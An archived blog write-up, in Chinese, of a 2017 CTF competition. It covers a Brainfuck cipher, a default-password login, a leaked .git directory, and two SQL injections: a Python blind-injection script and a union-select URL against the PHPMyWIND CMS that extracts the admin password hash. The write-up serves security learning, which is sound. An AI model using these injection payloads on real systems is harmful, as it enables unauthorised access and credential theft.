---
title: 广东省红帽杯网络安全攻防大赛 CTF - Write Up
author: imlonghao
blog_name: imlonghao
blog_url: https://imlonghao.com/
source_url: https://imlonghao.com/48.html
published_at: '2017-06-18'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags: []
summary: 广东省红帽杯网络安全攻防大赛 CTF
license: 版权归原作者所有
content_hash: sha256:b7a5bea8a3e712925d834adc631b9cea57bdb454213b6c8702889e270e0f1d25
---

> **原文标题**：广东省红帽杯网络安全攻防大赛 CTF - Write Up
> **作者 / 博客**：imlonghao（[imlonghao](https://imlonghao.com/)）
> **原文链接**：<https://imlonghao.com/48.html>
> **发布日期**：2017-06-18 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## 签到 / Misc / 10pt

本期的签到题没有难度，关注微信公众号「CTFer 的魔法棒」，关注后在公众号中发送 ctf 就会自动回复本题的 FLAG

![微信公众号回复 CTF 签到题的 Flag](./images/01.webp)

```
flag{BE78989E-1F00-8326-11AD-590B23F48AB3}
```

## brian(Y) / Crypto / 50pt

在我还在做签到题的时候就已经有队伍解出来这道题了，所以估计不会太难。

```
+++++ +++++ [->++ +++++ +++<] >++.+ +++++ .<+++ [->-- -<]>- -.+++ +++.<
++++[ ->+++ +<]>+ +++.< ++++[ ->--- -<]>- ----- .<+++ +++[- >---- --<]>
----- ----- -.+.- ..--- ---.. <++++ +++[- >++++ +++<] >.<++ +++++ [->--
----- <]>-- -.+++ .++++ ++.<+ +++++ [->++ ++++< ]>+++ +++++ .<+++ +++[-
>---- --<]> ----- ----- .---- ---.+ +++++ +.<++ ++++[ ->+++ +++<] >++++
+++++ .<+++ +++[- >---- --<]> ----- ----- -.--. ---.< +++++ ++[-> +++++
++<]> ++++. <++++ +++[- >---- ---<] >.+++ +.+++ +.<++ +[->- --<]> ---.<
+++++ ++[-> +++++ ++<]> +++++ +.<++ ++++[ ->--- ---<] >---- ----- --.+.
-.-.. ---.+ +++.< +++++ +[->+ +++++ <]>++ +++++ ++++. <++++ +++[- >----
---<] >---. <++++ +++[- >++++ +++<] >++.< +++++ +[->- ----- <]>-- -----
----- .<+++ +++++ [->++ +++++ +<]>+ +++++ ++++. <
```

观察可知，该密文主要由 +-<>[]. 组成。经过判断，这种语言称为 Brainfuck，一般由 +-<>[]., 八种字符组成。使用在线转换网站即可将密文转换回文本，<https://www.splitbrain.org/services/ook>

```
flag{e676600a-06b4-4a20-b159-d5654415d0c3}
```

## 后台 / Web / 200pt

我真的觉得这题给 200 分是放水的。

题目已经十分明显得暗示了答案

> 经典后台管理系统，系统建成于 2017 年，管理员以建成日期作为口令。

![经典后台管理系统登录页，包含 admin 用户名、密码和验证码输入框](./images/02.webp)

打开网页， `admin` 已经作为 `value` 的参数写在了用户名这一栏当中，可以十分肯定用户名就是 `admin`

而密码根据 `placeholder="........"` 的推测，是有 8 位数的，结合题目的暗示，即为今天的日期： `20170506`

输入验证码后登录，即可以轻松拿到 Flag

```
flag{2ac81311-0d7c-4f52-92ae-233ba3515a6d}
```

##刮刮乐 / Web / 100pt

一打开这个网页，首先我关注了他的网页源代码，源代码并没有给出太多的提示。

在网上进行了相关的搜索，发现这是一个网上一个经典的 canvas 刮刮乐代码，因此问题应该不再这里。

然后我将重点放在了这张图中

一开始以为是 png 隐写之类的，通过 binwalk 检测这应该只是一张纯粹的图片

```
imlonghao@imlonghao ~/下载$ binwalk 5286cd31708ef957.png

DECIMAL       HEXADECIMAL     DESCRIPTION
--------------------------------------------------------------------------------
0             0x0             PNG image, 403 x 214, 8-bit/color RGB, non-interlaced
77            0x4D            Zlib compressed data, default compression
```

然后我就关注在了图片本身，「信息泄露第一步」，应该就是暗示我们扫一下网站的目录。

很快我便发现了存在 `/.git/` 目录，然后套上了 GitHack

很快下载到了一个 `flag.php` 文件，我们的 flag 就躺在里面

![经典后台管理系统登录页，包含 admin 用户名、密码和验证码输入框](./images/02.webp)

```
flag{027ea8c2-7be2-4cec-aca3-b6ba400759e8}
```

## thinkseeker / Web / 300pt

这题开始便有意思了，网页打开就是一个非常简单的提交登录框，估计就是 SQL 注入类型的。

![thinkseeker 题目的用户 ID 与密码登录表单](./images/03.webp)

随便输入了一个 `userid` 和密码，他是以 GET 的方式提交到 / 这个文件的，构成的 URL 就是 <http://106.75.117.4:3083/?userid=1&password=1>

但是他始终提示我们 `Bad token!` ，一开始也卡了挺久，后来想应该是和其他参数一样，于是构造了个 `http://106.75.117.4:3083/?userid=1&password=1&token=blablabla` 的链接

经过一轮测试，token 应该为 admin 的 MD5 值，然后我们便通过了 token 的检测。

userid 通常按照数据库的自增的话，应该第一个就是 1，然后我们知道了这个用户的 userid 为 1

然后进行 SQL 的测试，先看看他有什么被过滤的字符

`'` `"` `join` `union` , 这些被检测出来之后会提示 `inj code!` ，过滤得不多，还有挺多的发挥空间。

参考了网上的姿势，给 userid 使用了 `-1=1=0` ，多重判断之后也成功得通过了 userid 的检验，因此尝试从这里进行盲注。

于是写了个 Python 脚本进行处理，从 Flag 的第一位开始判断，逐位判断。

```python
import requests

url = 'http://106.75.117.4:3083/index.php?userid=(ascii(mid((select(flag)from(flag))from(%s)for(1)))=%s)&password=123456&token=21232f297a57a5a743894a0e4a801fc3'
payloads = '{}-0123456789QWERTYUIOPLKJHGFDSAZXCVBNMqwertyuioplkjhgfdsazxcvbnm'
flag = ''

for i in range(1, 40):
    for payload in payloads:
        text = requests.get(url % (i, ord(payload))).text
        if 'error userid' not in text:
            flag += payload
            continue
    print(flag)

flag{71fb58931b330a83eba9b25e40ac437a}
```

![thinkseeker 布尔盲注脚本逐位提取 Flag 的运行结果](./images/04.png)

## PHPMyWIND / Web / 200pt

![PHPMyWIND 网站标志](./images/05.webp)

首先看了看网站的 Logo，所使用的版本应该是 2014 年之前的，也就是说我们有很多选择可以进行操作。

我所使用的注入点是 `shoppingcart.php` 这个文件，注入的结果可以直接以 title 的形式返回出来，比较方便。

首先直接访问

```
http://106.75.96.7:3089/shoppingcart.php?a=addshopingcart&goodsid=1 and @`'` /*!50000union*/ select null,null,null,null,null,null,null,null,null,null,(Select concat(username,0x7e,password) from `pmw_admin` where id=1),null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null from pmw_admin where 1=1 or @`'`&buynum=1&goodsattr=tpcs
```

然后在查看我们的购物车

<http://106.75.96.7:3089/shoppingcart.php>

![PHPMyWIND 购物车页面中通过注入返回的管理员用户名与密码哈希](./images/06.webp)

我们就拿到了管理员的用户名和密码，分别是 `admin` 和 `4027875a97a7787b9032ea46dae45d05`

通过 CMD5 不难解出 4027875a97a7787b9032ea46dae45d05 的明文就是 666888

使用 admin 和 666888 即可登录到后台，后台的地址也是默认的地址：<http://106.75.96.7:3089/admin/>

本来是想通过后台 getshell 进行操作然后拿 Flag 的，但是管理员限制了所有上传目录权限，也禁止了修改网站的配置文件。

想了想上午题目刚出来的时候目标站被各种 phpinfo 所占据，影响到很多队伍参赛，我就断定应该是管理员故意禁止的，可能出题人并不希望我们拿 shell，而是应该将 Flag 写在了网站的某个地方，于是把所有能点的地方点了一遍。

最后找到了这个叫 默认模板文件管理 的地方，发现了我们的 Flag

![PHPMyWIND 后台的默认模板文件管理页面，显示 Flag 文件](./images/07.webp)

于是直接访问这个地址，顺利拿到 Flag

![访问 PHPMyWIND 站点的 Flag 文本文件后显示的比赛答案](./images/08.webp)

```
flag{14070c9e-bab5-47ec-88f7-9e574bd328f6}
```
